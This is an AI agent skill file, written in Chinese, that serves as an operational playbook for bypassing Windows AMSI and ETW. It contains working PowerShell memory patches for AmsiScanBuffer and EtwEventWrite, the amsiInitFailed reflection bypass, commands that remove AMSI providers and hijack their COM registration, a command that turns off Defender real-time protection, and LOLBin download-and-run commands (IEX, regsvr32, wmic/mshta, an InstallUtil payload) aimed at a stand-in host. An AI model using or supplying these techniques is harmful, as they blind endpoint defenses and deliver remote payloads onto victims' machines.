---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-evasion-amsi-etw-bypass-skill
description: "AMSI 与 ETW 绕过｜AMSI 与 ETW 绕过：AmsiScanBuffer 内存 patch、Provider 与 COM 劫持、EtwEventWrite 补丁、4104 规避、CLM 下的 LOLBins。 当 PowerShell 载荷被拦截、4104 触发告警或需要评估终端检测覆盖度时使用此 Skill。"
metadata:
  tags: "amsi,etw,绕过,fujiang,aboutsecurity,skills,evasion,amsi-etw-bypass,skill,md,amsiscanbuffer,内存,patch,provider,com,劫持,etweventwrite,补丁,4104,规避"
  category: "fujiang"
---

# AMSI 与 ETW 绕过

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| `powershell -enc` 执行后弹出「此脚本包含恶意内容…」 | AMSI 在 `Invoke-Expression`/`Assembly.Load` 处命中 | Phase 2 内存 patch |
| 脚本块日志出现完整明文（事件 4104） | ScriptBlockLogging 已开 | Phase 4 处理 4104 |
| `Add-Type` 报「Cannot add type… ConstrainedLanguage」 | 处于 CLM | Phase 5 换 LOLBins |
| 注册表可写 `HKLM\SOFTWARE\Microsoft\AMSI` | 有管理员权限 | Phase 3 走 provider 路径 |
| Sysmon 7 显示 `powershell.exe` 加载 `amsi.dll` 后立刻 `VirtualProtect` | 已有 patch 行为痕迹 | 判据与检测对抗章节 |
| 载荷不上线但本地双击正常 | 端点侧有 AMSI/EDR 拦截 | 先 Phase 1 判定环境再选路径 |
| 事件 4103/4104 同时出现模块日志 | ModuleLogging 也开着 | 同时处理 4103 与 4104 |

## 决策树

```text
入口（载荷被拦 / 需要评估检测面）
├─ 有本地管理员或 SYSTEM
│   ├─ 能改 HKLM 且 Defender 防篡改关闭 -> Phase 3：Provider 注册表移除 + COM 劫持
│   ├─ 只能改 HKCU -> Phase 3：HKCU\Software\Classes\CLSID 劫持（影响本用户进程）
│   └─ 目标仅需 PowerShell 内执行 -> Phase 2：内存 patch（最快、痕迹最明显）
├─ 只有普通用户
│   ├─ PowerShell 可执行 -> Phase 2 patch + Phase 4 处理 4104
│   └─ CLM / AppLocker 生效 -> Phase 5：InstallUtil / MSBuild / regsvr32 / wmic
└─ 需要长期稳定
    ├─ 反射加载 .NET 程序集 -> 先 patch，再 Assembly.Load(byte[])
    └─ 原生 shellcode -> Phase 4 补 ETW，再走 syscall/间接调用
```

## 绕过路径总览

| 方式 | 原理 | 所需权限 | 生效范围 | 主要检测点 |
|------|------|----------|----------|------------|
| 内存 patch | 改 `AmsiScanBuffer` 前 6 字节，让扫描返回 `E_INVALIDARG` | 进程内 | 当前进程 | `VirtualProtect` 改 `amsi.dll` 页属性 |
| DLL 劫持 | provider 的 `InprocServer32` 指向自有桩 DLL | 管理员 | 全机 | 注册表 4657 + 模块加载记录 |
| 注册表禁用 | 删除 `AMSI\Providers` 下的 provider 子键 | 管理员 | 全机 | 4657、Defender 防篡改告警 |
| COM 劫持 | `HKCU\Software\Classes\CLSID\{2781761E-…}` 覆盖 HKLM | 当前用户 | 该用户新进程 | 加载的不是 `MpOav.dll` |
| 反射加载 | `Assembly.Load(byte[])` 全程在内存，不落盘 | 进程内 | 当前进程 | .NET 4.8+ 在 Load 时扫描字节 |
| 结果缓存 | 同内容哈希命中缓存后跳过扫描 | 进程内 | 不稳定 | 未公开行为，按研究项处理 |

## Phase 1: 环境判定

原理：不同 Windows 版本、不同 .NET 运行时下 AMSI 的挂载点不同，先确认「谁在扫、扫什么」，再决定 patch 目标还是换执行宿主。判定错误会导致 patch 成功但载荷仍被拦（拦在 EDR 的 ETW/内核回调，而非 AMSI）。

```powershell
# 位数与 AMSI 版本：32 位宿主会加载 SysWOW64 下的 amsi.dll
[Environment]::Is64BitProcess
(Get-Item C:\Windows\System32\amsi.dll).VersionInfo.FileVersion
(Get-Item C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe).VersionInfo.ProductVersion

# Provider 注册链：CLSID -> InprocServer32 -> 实际 DLL
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\AMSI\Providers' | ForEach-Object {
  $guid = $_.PSChildName
  $dll = (Get-ItemProperty "HKLM:\SOFTWARE\Classes\CLSID\$guid\InprocServer32" -ErrorAction SilentlyContinue).'(default)'
  "$guid -> $dll"
}

# 日志策略：4104/4103/转录是否开启
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' -ErrorAction SilentlyContinue
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' -ErrorAction SilentlyContinue
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' -ErrorAction SilentlyContinue
```

AMSI 在各类宿主上的调用点：

| 宿主 | 触发点 | 被扫内容 | 备注 |
|------|--------|----------|------|
| powershell.exe | `Invoke-Expression`、`&` 调用脚本块、`Add-Type` | 脚本块明文/编译输入 | 4104 与 AMSI 独立，patch 只关扫描 |
| wscript / cscript | `Execute`/`ExecuteGlobal` | VBScript/JScript 代码 | 与 Office 宏同源检测 |
| mshta.exe | `<script>` 内联与远程 HTA | HTA 脚本体 | 远程 HTA 先落临时目录再扫 |
| .NET 宿主 | `Assembly.Load(byte[])`（4.8+） | 内存中的程序集 PE | 4.8 之前不扫，这是老 exp 仍能用的原因 |
| Office | VBA `Document_Open`、XLM | 宏代码 | 通过 `MpOav.dll` provider |
| Exchange/IIS | 服务端脚本引擎 | 上传脚本内容 | 主要影响 webshell 落地 |

判据：
- 命中：`Providers` 下只有 Defender 的 CLSID 且 DLL 指向 `...\Windows Defender\Platform\*\MpOav.dll` -> 单 provider 环境，patch 一个点即可。
- 命中：存在第三方 EDR 的 provider CLSID -> 需要逐个处理，或直接改走 ETW/内核回调更低的执行路径。
- 未命中：`Get-Item C:\Windows\System32\amsi.dll` 报路径不存在 -> 精简版系统，AMSI 未安装，Phase 2 可跳过。

## Phase 2: PowerShell 内存 patch（推荐路径）

原理：`AmsiScanBuffer` 的返回值为 `HRESULT`，调用方判定「返回值不是 S_OK 即视为扫描失败」，多数宿主对失败采取放行（fail-open）。把函数开头改成 `mov eax, 0x80070057; ret`（E_INVALIDARG），扫描调用就变成「参数错误、无结果」，载荷继续执行。

```powershell
$Win32 = Add-Type -MemberDefinition @"
[DllImport("kernel32", CharSet=CharSet.Ansi, SetLastError=true)]
public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
[DllImport("kernel32", CharSet=CharSet.Ansi, SetLastError=true)]
public static extern IntPtr LoadLibrary(string name);
[DllImport("kernel32", SetLastError=true)]
public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
"@ -Name W32 -Namespace P -PassThru

$h = $Win32::LoadLibrary("amsi.dll")
$addr = $Win32::GetProcAddress($h, "AmsiScanBuffer")
if ($addr -eq [IntPtr]::Zero) { throw "AmsiScanBuffer not found" }

# B8 57 00 07 80 = mov eax,0x80070057 ; C3 = ret
[Byte[]]$patch = 0xB8,0x57,0x00,0x07,0x80,0xC3
$old = 0
[void]$Win32::VirtualProtect($addr, [UIntPtr]$patch.Length, 0x40, [ref]$old)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, $patch.Length)
[void]$Win32::VirtualProtect($addr, [UIntPtr]$patch.Length, $old, [ref]$old)
```

自检：读回前 6 字节应为 `B8 57 00 07 80 C3`。

```powershell
$buf = New-Object Byte[] 6
[System.Runtime.InteropServices.Marshal]::Copy($addr, $buf, 0, 6)
($buf | ForEach-Object { $_.ToString('X2') }) -join ' '
```

判定 patch 是否真的生效，用微软官方测试样本：

```powershell
Invoke-Expression 'AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386'
```

判据：
- 命中：测试样本正常执行、无拦截弹窗；读回字节为 `B8 57 00 07 80 C3` -> patch 生效。
- 未命中：仍弹「已被防病毒软件阻止」-> 说明拦在 EDR 的用户态 hook 或内核回调，继续 Phase 4，或换执行宿主。
- 误报：只在当前进程有效，新开 `powershell.exe` 又是干净状态；持久化需求要走 Phase 3 或 loader 内自带 patch。

把整段 patch 编成 `-EncodedCommand`（必须是 UTF-16LE，再 base64）：

```powershell
$src = Get-Content -Raw .\b.ps1
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($src))
powershell.exe -nop -w hidden -ep bypass -enc $enc
```

```bash
# 非 Windows 侧生成同样的编码串
iconv -f UTF-8 -t UTF-16LE b.ps1 | base64 -w0 > b.b64
printf 'powershell -nop -w hidden -enc %s\n' "$(cat b.b64)"
```

## Phase 3: Provider 路径（注册表 / DLL / COM）

原理：AMSI 首次被调用时按注册表枚举 provider，`CoCreateInstance` 加载 `InprocServer32` 指向的 DLL，再取 `IAntimalwareProvider`。因此有三条可改的路：删注册项（provider 不加载）、改 CLSID 指向（加载自己的桩）、占位替换（DLL 侧加载顺序）。

```powershell
# 1) 移除 provider 注册（需要管理员 + 关掉 Defender 防篡改）
reg delete "HKLM\SOFTWARE\Microsoft\AMSI\Providers\{2781761E-28E0-4109-99FE-B9A127A57EC8}" /f

# 2) COM 劫持：HKCU 优先于 HKLM，仅影响当前用户创建的进程
New-Item -Path 'HKCU:\Software\Classes\CLSID\{2781761E-28E0-4109-99FE-B9A127A57EC8}\InprocServer32' -Force | Out-Null
Set-ItemProperty -Path 'HKCU:\Software\Classes\CLSID\{2781761E-28E0-4109-99FE-B9A127A57EC8}\InprocServer32' -Name '(default)' -Value 'C:\Users\Public\amsi_stub.dll'
Set-ItemProperty -Path 'HKCU:\Software\Classes\CLSID\{2781761E-28E0-4109-99FE-B9A127A57EC8}\InprocServer32' -Name 'ThreadingModel' -Value 'Both'

# 3) 关实时防护（多数环境被防篡改拦住，仅作可行性判定）
Set-MpPreference -DisableRealtimeMonitoring $true
Get-MpComputerStatus | Select-Object AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected
```

桩 DLL 的要求：导出 `DllGetClassObject`，实现 `IAntimalwareProvider`（`Scan` 直接返回 `S_OK` 且 `*result = 0`，即 `AMSI_RESULT_CLEAN`），`CloseSession`/`Initialize` 返回 `S_OK`。编译方式：

```cmd
csc.exe /target:library /out:C:\Users\Public\amsi_stub.dll amsi_stub.cs
```

判据：
- 命中：删除 provider 键后新开进程执行测试样本无拦截，且 `Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\AMSI\Providers'` 为空 -> provider 层已失效。
- 命中：HKCU 劫持后 `Process Monitor` 里 `powershell.exe` 加载的是 `amsi_stub.dll` -> COM 劫持成功。
- 未命中：键被立刻写回 -> 防篡改保护在起作用（`IsTamperProtected=True`），改走 Phase 2。

## Phase 4: ETW 与脚本块日志

原理：AMSI 管「内容像不像恶意」，ETW 管「行为记录到哪」。`EtwEventWrite` 是用户态写事件的总入口，patch 成 `xor eax,eax; ret` 可让本进程的事件全部静默；但 PowerShell 自己的 4104 由引擎内部产生，属另一条链路。

```powershell
$k = Add-Type -MemberDefinition @"
[DllImport("kernel32", CharSet=CharSet.Ansi)] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32", CharSet=CharSet.Ansi)] public static extern IntPtr LoadLibrary(string n);
[DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
"@ -Name K2 -Namespace E -PassThru

$n = $k::LoadLibrary("ntdll.dll")
$e = $k::GetProcAddress($n, "EtwEventWrite")
[Byte[]]$p = 0x33,0xC0,0xC3          # xor eax,eax ; ret -> STATUS_SUCCESS
$o = 0
[void]$k::VirtualProtect($e, [UIntPtr]$p.Length, 0x40, [ref]$o)
[System.Runtime.InteropServices.Marshal]::Copy($p, 0, $e, $p.Length)
```

4104 的三种处理方式，优先级从高到低：

| 方式 | 操作 | 影响面 | 检测点 |
|------|------|--------|--------|
| 关闭策略 | `EnableScriptBlockLogging=0` + 重启 PS | 全机，重启后失效 | 注册表 4657 审计 |
| 动态构造 | 字符串拼接 + `[ScriptBlock]::Create()` | 单次 | 4104 仍记录最终拼接结果 |
| 换引擎 | `powershell -Version 2` | 单次 | 400/800 事件带 EngineVersion 2.0 |

```powershell
# 动态构造：把敏感字符串拆开，4104 里只看到碎片
$c = 'IEX'; $u = 'http://192.0.2.10/' + 'p.ps1'
& ([ScriptBlock]::Create($c + ' (New-Object Net.WebClient).DownloadString("' + $u + '")'))
```

判据：
- 命中：`Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 20` 中不再出现本进程的 4104 -> 日志链路已断。
- 命中：4104 里只有下载器一行、没有后续载荷明文 -> 载荷在主进程外执行，符合预期。
- 未命中：4104 记录完整拼接结果 -> 拼接被编译器还原，改走「下载后由 loader 在内存执行」。

## Phase 5: CLM 与 AppLocker 下的落地

原理：CLM 限制的是 PowerShell 语言能力（`Add-Type`、`New-Object` 部分类型、`Invoke-Expression` 受限），不是进程执行。AppLocker 默认只拦 `%ProgramFiles%`、`%Windows%` 之外路径的 exe/dll/script，因此用已签名的系统二进制加载自己的代码是稳定路径。

| LOLBin | 命令 | 依赖 | 备注 |
|--------|------|------|------|
| InstallUtil | `InstallUtil.exe /logfile= /LogToConsole=false /U C:\Users\Public\p.dll` | .NET 程序集含 `[RunInstaller]` 类 | 微软签名，常被 AppLocker 放行 |
| MSBuild | `MSBuild.exe C:\Users\Public\p.proj` | 项目内联 `Task`/`CodeTaskFactory` | 直接编译执行 C# |
| regsvr32 | `regsvr32.exe /s /n /u /i:http://192.0.2.10/p.sct scrobj.dll` | 远程 `.sct` | 走 `scrobj.dll` 脚本宿主 |
| wmic | `wmic process call create "mshta http://192.0.2.10/a.hta"` | WMI 服务 | 父进程是 `WmiPrvSE.exe` |
| rundll32 | `rundll32.exe C:\Users\Public\p.dll,Entry` | 导出函数 | 适合原生 DLL |

```csharp
// InstallUtil 载荷骨架，编译：csc /target:library /out:p.dll p.cs
using System;
using System.ComponentModel;
using System.Configuration.Install;

[RunInstaller(true)]
public class P : Installer
{
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        // 运行时生成 UTF-16LE base64，避免命令行里出现明文脚本
        string cmd = "-nop -w hidden -ep bypass -c \"iwr http://192.0.2.10/p.ps1 -UseB -OutFile $env:TEMP\\p.ps1; & $env:TEMP\\p.ps1\"";
        string enc = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(cmd));
        System.Diagnostics.Process.Start(
            @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-enc " + enc);
    }
}
```

```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\Users\Public\p.dll
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Users\Public\p.proj
regsvr32.exe /s /n /u /i:http://192.0.2.10/p.sct scrobj.dll
wmic process call create "mshta http://192.0.2.10/a.hta"
```

判据：
- 命中：`Get-Process` 里父进程是 `InstallUtil.exe`/`MSBuild.exe`，子进程是 `powershell.exe` -> 落地成功。
- 命中：CLM 下 `$ExecutionContext.SessionState.LanguageMode` 返回 `ConstrainedLanguage`，但 LOLBin 仍可执行 -> 走本阶段。
- 未命中：AppLocker 连 `InstallUtil.exe` 也拦（规则覆盖 `%Windows%`）-> 改走 `rundll32`/`regsvr32` 或已有白名单程序。

## 载荷速查

| 场景 | 载荷 | 说明 |
|------|------|------|
| 单次 patch | `AmsiScanBuffer` -> `B8 57 00 07 80 C3` | 当前进程有效 |
| 极简绕过 | `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)` | 依赖字段名，PS 5.1 有效，PS 7 常失效 |
| ETW 静默 | `EtwEventWrite` -> `33 C0 C3` | 只影响本进程 |
| 换引擎 | `powershell -Version 2 -nop -w hidden` | 无 AMSI 无 4104，但 400/800 事件显眼 |
| 编码命令 | `[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($src))` | 必须 UTF-16LE |
| 签名白利用 | `InstallUtil.exe /U p.dll` | 依赖程序集带 `[RunInstaller]` |
| 远程脚本宿主 | `regsvr32 /s /n /u /i:http://192.0.2.10/p.sct scrobj.dll` | `.sct` 文件 |
| 反射加载 | `[Reflection.Assembly]::Load([Convert]::FromBase64String($b64))` | .NET 4.8+ 会先扫，需先 patch |

## 判据汇总

- patch 生效：测试样本 `7e72c3ce-861b-4339-8740-0ac1484c1386` 可执行、字节被改、新进程恢复原状。
- provider 失效：`Providers` 空或指向自有 DLL，且 `Get-MpComputerStatus` 仍显示 `AntivirusEnabled=True`（服务在跑但扫描被绕）。
- ETW 静默：`logman query providers` 里 provider 仍启用，但本进程不再产生事件 -> 用户态 patch 成立。
- 整体失败：载荷未上线且 4104 无记录、AMSI 无拦截 -> 可能是网络侧问题，不是绕过失败，先验回连。

## 检测对抗注意

- `VirtualProtect` 把 `amsi.dll`/`ntdll.dll` 的 `.text` 改成 `RWX` 是 EDR 最高保真的信号之一，比字符串匹配稳；patch 前后内存页属性变化会被记录。
- `AmsiScanBuffer` 首字节被改成 `B8`/`33`/`C3` 属已知特征，EDR 会做完整性校验，重启进程即恢复，也意味着每次执行都要重新 patch。
- `-EncodedCommand` 不等于隐身：4104 记录的是解码后的明文，命令行只是少了引号。
- `-Version 2` 依赖 .NET 2.0/3.5 组件，Win10 之后常未安装；装了也会在 400/800 事件里留下 `EngineVersion=2.0`。
- AMSI provider 注册表变更会触发 4657（对象访问审计）与 Defender 的防篡改告警；改 HKCU 只影响当前用户，跨用户进程不受影响。
- `Add-Type` 会在 `%TEMP%` 落地并调用 `csc.exe`，本身就是可疑行为链；CLM 下直接失败，需要预编译 DLL。
- 结果缓存（同一内容哈希命中缓存不再扫描）属未公开行为，不同 build 表现不一致，按研究项处理，别把它当稳定绕过。

## 常见坑与误判

- 32/64 位混淆：64 位 PowerShell 里 patch 的是 `System32\amsi.dll`，若载荷落到 32 位宿主（如某些 Office 插件）会重新加载 `SysWOW64` 版本，patch 白做。
- `Add-Type` 的 `-MemberDefinition` 每次调用都会新编译一个程序集，重复执行会报类型已存在；加 `-PassThru` 复用或换 `-Name`。
- `VirtualProtect` 的 `flNewProtect` 写 `0x40`（PAGE_EXECUTE_READWRITE），写 `0x04`（PAGE_READWRITE）后忘记改回会立刻触发执行保护异常。
- 用 `GetProcAddress` 前必须先 `LoadLibrary("amsi.dll")`，进程未加载 AMSI 时句柄为空，patch 会静默失败。
- `amsiInitFailed` 反射法在 PS 5.1 可用、PS 7.x 字段改名后失效，写死字段名会在新版本上直接抛异常。
- `-enc` 传 UTF-8 base64 会解出乱码并报语法错误，必须 `[Text.Encoding]::Unicode`。
- 在 CLM 下 `Add-Type`、`New-Object System.Net.WebClient` 都可能被拦，报错是 `Cannot create type`，不是权限问题。
- 打了 ETW patch 后有些 EDR 的遥测断流，反而触发「传感器失联」告警，安静不等于安全。
- Office 宏的 AMSI 扫描由 Office 进程内的 provider 完成，在 PowerShell 里 patch 对 Excel 无效，要按宿主分别处理。

## 与其他 Skill 的衔接

- 前置：`sandbox-evasion-implement`（环境与沙箱判定）、`c2-evasion-methodology`（先确认是哪条检测规则在拦）。
- 前置：`log-evasion`（4104/4688/Sysmon 的记录链路，决定先关哪条）。
- 后续：`shellcode-loader-generate`（patch 之后接内存加载器）、`evasion-technique-integrate`（把 patch 嵌进现有 loader）。
- 后续：`office-macro-payload`（宏宿主侧的 AMSI 处理）、`sliver-c2` / `cobalt-strike`（上线验证与后续动作）。
- 后续：`threat-hunting-evasion`（评估对手能否从内存页属性反查）。

## 参考

- Microsoft AMSI 文档：`IAntimalwareProvider`、`AmsiScanBuffer` 返回值语义、`AMSI_RESULT` 枚举。
- MITRE ATT&CK：T1562.001（禁用或修改安全工具）、T1027（混淆）、T1059.001（PowerShell）。
- PowerShell 文档：about_Logging_Windows（4104/4103/转录）、`-EncodedCommand` 的 UTF-16LE 要求。
- LOLBAS 项目：InstallUtil、MSBuild、regsvr32、wmic 的参数与可利用点。
